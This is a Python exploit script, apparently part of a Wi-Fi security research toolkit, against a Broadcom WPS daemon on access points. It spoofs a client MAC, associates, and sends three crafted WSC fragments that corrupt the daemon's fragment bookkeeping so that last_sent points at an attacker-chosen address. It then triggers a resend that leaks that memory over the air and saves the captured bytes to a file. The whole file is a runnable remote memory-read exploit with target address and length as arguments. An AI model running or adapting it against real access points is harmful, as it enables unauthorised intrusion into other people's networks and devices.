#!/usr/bin/env python3
"""Read memory WITHOUT writing the target: hijack last_sent, then make the
daemon resend it.

sendNextFrag always writes a 32-byte header at target-32 before transmitting,
which is what kills the daemon on heap reads. resend_last_sent() instead calls
send_data(last_sent, last_sent_len) directly:

  frag A  MF|LF 1398 zeros                    -> copy at frags+14
  frag B  MF 664 bytes: total_bytes=0xffff at 0x800, 0x584 at 0x804
                                              -> after += 664, total_received=0x81C
  frag C  final 8 bytes at 0x81C: last_sent=<target>, last_sent_len=<len>
          -> totals reset, junk message errors (no send expected)
  trigger identity response -> "resend last sent" -> frame payload is memory
          from <target>+14, addressed by whatever is at <target>

Capture is wide (any addr1) because the target's first bytes are the frame's
destination.

usage:
  uv run python probe_resend.py <bssid> --target 0x81f0cfac --length 64
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_captures import sink  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398
FRAG_B_START = 14 + FRAG_MAX
FRAG_B_LEN = 0x81C - FRAG_B_START          # 664


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth reason {ev.leave_reason}"
    if ev.eap is not None:
        return f"id={ev.eap.eap_id} code={ev.eap.eap_code} op=0x{ev.eap.wsc_opcode:02x}"
    return "event"


async def fack(transport, wait):
    deadline = time.monotonic() + wait
    while (rem := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, rem))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return None
        if ev.eap is not None and ev.eap.wsc_opcode == M.WSC_FRAG_ACK:
            return ev
    return None


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    if not await iface.connect():
        print("[-] adapter connect failed")
        return 1
    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    seen = []

    def wide_cb(pkt) -> None:
        f = pkt.raw
        if len(f) < 40 or f[10:16] != bssid:
            return
        if (f[0] & 0x0C) == 0:      # skip management (beacons etc.)
            return
        seen.append(bytes(f))

    iface.register_rx_callback(wide_cb)

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        ident, wsc, early = await enter_wps(transport, send)
        print(f"[*] session: identity={ident} start={wsc} early={describe(early) if early else None}")
        if early is not None or wsc is None:
            print("[-] no session")
            return 1

        frag_a = bytes(FRAG_MAX)
        frag_b = bytearray(FRAG_B_LEN)
        frag_b[0x800 - FRAG_B_START:0x804 - FRAG_B_START] = _u32(0xFFFF)
        frag_b[0x804 - FRAG_B_START:0x808 - FRAG_B_START] = _u32(0x584)
        frag_c = _u32(args.target) + _u32(args.length)

        transport.drain()
        await send(_wsc(0x61, frag_a, declared=0xFFFF, mf=True))
        ev = await fack(transport, args.wait)
        print(f"[*] frag A: {describe(ev)}")
        if ev is None:
            return 1
        await send(_wsc(ev.eap.eap_id, bytes(frag_b), mf=True))
        ev = await fack(transport, args.wait)
        print(f"[*] frag B: {describe(ev)}")
        if ev is None:
            return 1
        transport.drain()
        await send(_wsc(ev.eap.eap_id, frag_c, mf=False))
        print(f"[*] frag C written: last_sent=0x{args.target:x} len={args.length}")
        await asyncio.sleep(0.4)

        seen.clear()
        for i in range(3):
            await send(M.eap_identity_response((0x80 + i) & 0xFF, M.ENROLLEE_IDENTITY))
            await asyncio.sleep(0.6)
        await asyncio.sleep(1.0)

        print(f"[=] captured {len(seen)} data frames from the AP after the trigger")
        for f in seen[:12]:
            dst = ":".join("%02x" % b for b in f[4:10])
            print(f"    dst={dst} len={len(f)} head={f[:48].hex()}")
        if seen:
            payload = seen[0][32:]
            print(f"[=] first frame payload ({len(payload)}B): {payload[:64].hex()}")
            sink(f"resend_{args.target:08x}.bin").write_bytes(payload)
        return 0
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="")
    parser.add_argument("--target", type=lambda s: int(s, 0), required=True)
    parser.add_argument("--length", type=int, default=64)
    parser.add_argument("--wait", type=float, default=4.0)
    args = parser.parse_args()
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
